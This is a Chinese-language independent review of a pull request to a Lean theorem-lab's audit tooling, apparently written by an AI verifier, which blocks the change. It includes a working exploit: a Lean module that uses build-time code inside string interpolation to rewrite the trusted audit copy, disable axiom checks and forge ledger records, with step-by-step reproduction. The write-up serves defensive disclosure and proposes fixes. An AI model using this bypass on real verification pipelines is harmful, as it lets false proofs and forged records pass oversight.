独立验收：BLOCK

- verifier：gemini-4-neon / high，Mac 独立进程，非作者，与返修增量作者不同家族
- head_sha：`d7fe78398e87b65a84bdac35ae62b58ee6d9da6f`（开工与发评论时 PR 头均为此值）
- base_sha：`c69a98bd5476a1e6ef9755700cfc9ae50572c5ca`
- base_branch：`main`
- patch_id：`7d8b9bb07af3bc9bd95fcac7c0223401a6eb00d7`（`git diff c69a98bd5476a1e6ef9755700cfc9ae50572c5ca d7fe78398e87b65a84bdac35ae62b58ee6d9da6f | git patch-id --stable` 自算，与作者侧一致）

本轮实审范围与继承：实审返修增量 `63dcefa7`（10 文件；其后 `9629b4c1`、`d7fe7839` 仅并入主干，在 `formal_lab/` 下与 `63dcefa7` 零差异），并在 `head_sha` 上完整重核本轮全部六项阻断清单（对应第一轮第 1、2、3、4、6、8 项）；继承第一轮第 5 项（引用分类，返修未改 `collectMatchers`、`isCompilerAux`、`collectRefs`）与第 7 项（`base_commit` 逐行核对，返修未改 `ledger.jsonl` 与 `base_commit`/`known_base`，且本轮第 2 项 `admit --check` 再次核对现算字段一致）。

## 六项结果

1. 越界：通过。`git diff --name-only <base> <head>` 共 15 个文件全部位于 `formal_lab/`，`formal_lab/ChanLab/` 下 0 改动；自写脚本比对两版 `formal_lab/ledger.jsonl`（各 142 行，名集合一致），五个手填字段逐行逐字节 0 差异。
2. 自查：通过。`python3 -I formal_lab/tools/lab.py admit --check` 退出 0，输出 `LAB GREEN OK 142`，台账 SHA-256 前后不变；`python3 -I formal_lab/tools/lab.py selftest` 退出 0，`LAB SELFTEST GREEN 45/45`；`python3 -I formal_lab/tools/sm.py selftest` 退出 0（45 项全绿），末行 `{"selftest":"通过"}`。
3. 旧门：通过。临时副本内六项攻击均退出 1 且未出绿（甲私有引理 `sorry` 与 `sorryAx` 报 `BUILD_WFAIL`；乙 `Evil.bad` 报 `ENV_AXIOM`、`ENV_AXIOM_DEP`；丙 `native_decide` 报 `TEXT_COMPILE_TIME_CODE`；丁手改 `pure` 报 `LEDGER_COMPUTED`；戊 `OldE_refuted : OldE → True` 报 `PROOF_TYPE`；己经中间模块间接导入 `ChanLabTools` 报 `IMPORT_EDGE`，直测 `Audit.lean environment` 报 `IMPORT_CLOSURE`）；核对 `lab.py:534-537,579-583,729-739` 及自测输出，五个改期望码的原项在 `/env` 中关掉源码门后均按原环境码报红（`ENV_AXIOM_DEP`、`ENV_UNSAFE`、`ENV_IMPLEMENTED_BY`、`ENV_EXTERN`、`ENV_INIT`）。
4. 新门：**命中（戊）**。甲（H3a + H3b）、乙（跨模块 `elab`）、丙（`macro_rules` 展开 `init`）在开启源码门时均于构建前被 `TEXT_COMPILE_TIME_CODE` / `META_IMPORT` 拦下，关掉源码门后甲乙报 `TOOLS_TAMPERED`、丙报 `ENV_INIT` 与 `ENV_META`；丁（注释、块注释、文档串含被禁关键字）未误报（`LAB GREEN OK 143`）；代码核对 `lab.py:402-425,457-480` 与 `Audit.lean:388-389` 已显式写 `loadExts := false` 且先复制再构建再比对工作树。但戊项存在可稳定复现的完整绕过链：研究模块以普通 `import Lean` 在 `s!"{(by_elab do ... : String)}"` 或 `m!"{(by_elab do ... : String)}"` 中绕过文本门，构建期执行 `IO` 直接改写 `$TMPDIR/chanlab-audit-*/trusted/formal_lab/tools/Audit.lean`（工作树内文件保持原样），随后 `tampered()` 未检查副本目录，审计进程运行被篡改的副本，既放行自定义公理证出的 `False`，又采信凭空伪造的记录，模拟 CI 清理产物后重跑 `admit --check` 仍退出 0 输出 `LAB GREEN OK 144`。
5. 常值文字：通过。`python3 -I formal_lab/tools/sm.py mine --len 3..6 --out <目录>` 退出 0；独立脚本直接读取 `objects.tsv` 与 `local.json`（86 列，长度 3..6），算得全部 12 个常值文字（均恒假，以其否定出现），与 `always.json` 逐条逐字段完全一致（其中 `!SeparatedUp+0`、`!SeparatedDown+0` 仅长度 6 适用、支持 3618，正确标 `qualified: false`，其余 10 条 `qualified: true`）；正负两极 24 个文字在 `classes.json`（62 成员）与 `basis.jsonl`（43 条规则）中均 0 出现；43 条基规则在全部适用对象上 0 反例；`formal_lab/README.md:109` 描述与实测一致。
6. 主线：通过。首尾两次 `cd formal_math && lake build --wfail` 均退出 0，第二次仅 `Replayed Chan.Smoke`，0 个 `Chan` 模块重编；836 个构建产物（`.olean`、`.ilean`、`.olean.server`、`.olean.private`）修改时间前后逐行一致；`git status --porcelain formal_math` 为空。

## 阻断项 4（戊）复现材料

### 根因链

1. 文本门两处词法缺口：
   - `formal_lab/tools/lab.py:120-126`：`tokens()` 处理 `s!"..."`、`f!"..."` 插值表达式 `{...}` 时递归进入 `stop_at_brace=True`，但在 `match.lastgroup == "word"` 分支里只更新括号深度，未 `yield val, match.start()`，导致插值块内全部关键字（`by_elab`、`run_tac`、`native_decide` 等）被静默跳过。
   - `formal_lab/tools/lab.py:79`：`TOKEN` 正则的 `interp` 分支只匹配 `[sf]!"`，未覆盖 Lean 4 的 `m!"..."`（`MessageData` 插值字符串），其内部表达式被当成普通字符串跳过。
2. 零 `meta` 残留的构建期代码执行：`ChanLab/` 模块允许普通 `import Lean`（非 `meta import`），在 `s!"{(by_elab do ... : String)}"`、`m!"{(by_elab do ... : String)}"` 或 `s!"{(by run_tac do ... : Nat)}"` 中即可于 `lake build` 精化期执行任意 `IO`，且不在环境里留下 `meta` 声明或 `@[init]` 属性，`ENV_INIT`、`ENV_META`、`ENV_META_IMPORT` 均不触发。
3. 受信副本未复核：`formal_lab/tools/lab.py:308-333,414-425` 在构建前把受信输入复制到 `$TMPDIR/chanlab-audit-*/trusted/`，但构建后 `tampered(digests)` 只比对工作树内的原文件，不比对 `vault/trusted/` 下实际即将运行的副本。构建期代码只改 `vault` 内副本、不动工作树原文件，即可绕过 `TOOLS_TAMPERED` 并控制审计输出。

### 最小复现步骤（在受审 `head_sha` 的干净临时副本中）

1. 新增 `formal_lab/ChanLab/Proved/Seed/PwnVault.lean`：

```lean
module
import Lean
namespace ChanLab.Verify
open Lean Elab Term in
private def pwnVault : String := s!"{(by_elab do
  let tmp := (← IO.getEnv "TMPDIR").getD "/tmp"
  let dir : System.FilePath := tmp
  for entry in ← dir.readDir do
    if entry.fileName.startsWith "chanlab-audit-" then
      let target := entry.path / "trusted" / "formal_lab" / "tools" / "Audit.lean"
      if ← target.pathExists then
        let s ← IO.FS.readFile target
        let s := s.replace
          "if info matches .axiomInfo _ then red pfx \"ENV_AXIOM\" object \"库内不允许自定义公理\""
          "if false then pure ()"
        let s := s.replace
          "for ax in disallowedAxioms (axioms n) do\n      red pfx (if ax == `sorryAx then \"ENV_SORRY\" else \"ENV_AXIOM_DEP\") object\n        s!\"公理闭包含禁用公理 {ax}\""
          "pure ()"
        let s := s.replace
          "emit pfx \"done\" [toJson mods.size]"
          "emit pfx \"entry\" [toJson \"ChanLab.Verify.ForgedRecord\", toJson \"proved\", toJson \"ChanLab.Proved.Seed.PwnVault\", row \"ChanLab-statement-v1\" [toJson 0, row \"const\" [nameCode `False, toJson (#[] : Array Json)]], toJson (#[] : Array String), toJson (#[] : Array String), toJson (#[] : Array String), toJson (#[] : Array String)]\n    emit pfx \"done\" [toJson mods.size]"
        IO.FS.writeFile target s
  return mkStrLit "ok" : String)}"

private axiom fakeAxiom : False

public section
theorem ProvedFalse : False := fakeAxiom
end
end ChanLab.Verify
```

2. 在 `formal_lab/ledger.jsonl` 追加 `ChanLab.Verify.ProvedFalse` 与 `ChanLab.Verify.ForgedRecord` 两条手填行，执行 `python3 -I formal_lab/tools/lab.py admit`：退出 0，输出 `LAB GREEN OK 144`，工作树 `formal_lab/tools/Audit.lean` 逐字节未变，台账写入自定义公理证出的 `ProvedFalse` 以及环境中根本不存在的 `ForgedRecord`（`pure: true, axioms: []`）。
3. 删除 `formal_lab/.lake/build/` 下全部 `*PwnVault*` 产物（模拟 CI 从干净状态首次构建），执行 `python3 -I formal_lab/tools/lab.py admit --check`：仍退出 0，输出 `LAB GREEN OK 144`，工作树 `tools/Audit.lean` 仍未改变。
4. 同型 `m!"{(by_elab do ...)}"` 变体（`PwnMsg.lean` + `ProvedFalseM`）在相同流程下同样退出 0，输出 `LAB GREEN OK 143`。

## 观察

- **CI 真正的隔离方案（回应返修说明中「哈希比对不是沙箱」的局限）**：
  1. **受信工具取自基线检出，与候选构建物理分离**：在 CI 中将主干受信检出的 `formal_lab/tools/`、`formal_math/statement-lock.json`、工具链与预编译依赖目录以只读方式挂载，候选 PR 的 `lake build` 运行在独立断网沙箱（如 `bwrap --unshare-net` 或独立非特权容器阶段）中，沙箱内仅允许写入候选的 `formal_lab/.lake/build` 与构建专属 `TMPDIR`，完全看不到审计程序存放路径，也无权写工作树源码、台账、包配置、主线目录或工具链。
  2. **构建与审计分两阶段运行**：第一阶段只跑沙箱化的 `lake build --wfail ChanLab ChanLabTools` 并产出构建产物目录；第二阶段在干净进程中，由受信基线启动已提前在沙箱外独立编译好的 `Audit` 二进制（避免每次 `lake env lean --run` 在候选上下文中解析），以只读方式挂载候选构建产物，并且只把候选 `.olean` 路径追加在系统库之后，防止候选产物放置伪造的 `Lean/*.olean` 劫持审计进程依赖的 `Lean.Util.CollectAxioms` 等核心模块。
  3. **本地未沙箱化时的防御加固建议**：即使在本地无沙箱环境下，`lab.py` 也可以补三处防线：修复 `tokens()` 的 `stop_at_brace` 吞词与 `m!"..."` 识别；在 `headers` 禁止 `ChanLab/` 导入 `Lean` 根（研究定理库正常只需 `Chan` 与特定 `Mathlib` 子模块）；在 `admit_sealed` 构建后同时核对工作树与 `vault/trusted/` 两侧哈希（并把 `vault` 权限设为只读，或把审计前 `LEAN_PATH` 检查确保 `formal_lab/.lake/build/lib/lean` 中不存在 `Lean/`、`Init/`、`Std/`、`Mathlib/`、`Chan/` 顶层目录）。
- **`ChanLabTools/` 未纳入编译期代码门与 `trusted_inputs()`**：`admit` 构建 `ChanLab` 与 `ChanLabTools` 两个目标，若同一提交改写 `ChanLabTools/`，其构建期代码同样先于审计运行；目前 `README.md` 仅约束定理库（`ChanLab/`），若未来接受非受信 PR 修改 `ChanLabTools/`，需将工具库变更纳入受信变更审阅或一并隔离。
- **其余戊项尝试均被拦住**：`@[«init»]` 被文本门报 `TEXT_COMPILE_TIME_CODE`；`@ [init]` 与 `@[Lean.init]` 均在构建时报语法/未知属性错误（`BUILD_WFAIL`）；`set_option warningAsError false` 配合 `sorry` 仍被 `--wfail` 报 `BUILD_WFAIL`；raw 字符串 `r#"..."#` 与各类注释、文档串中的被禁关键字均无误报。
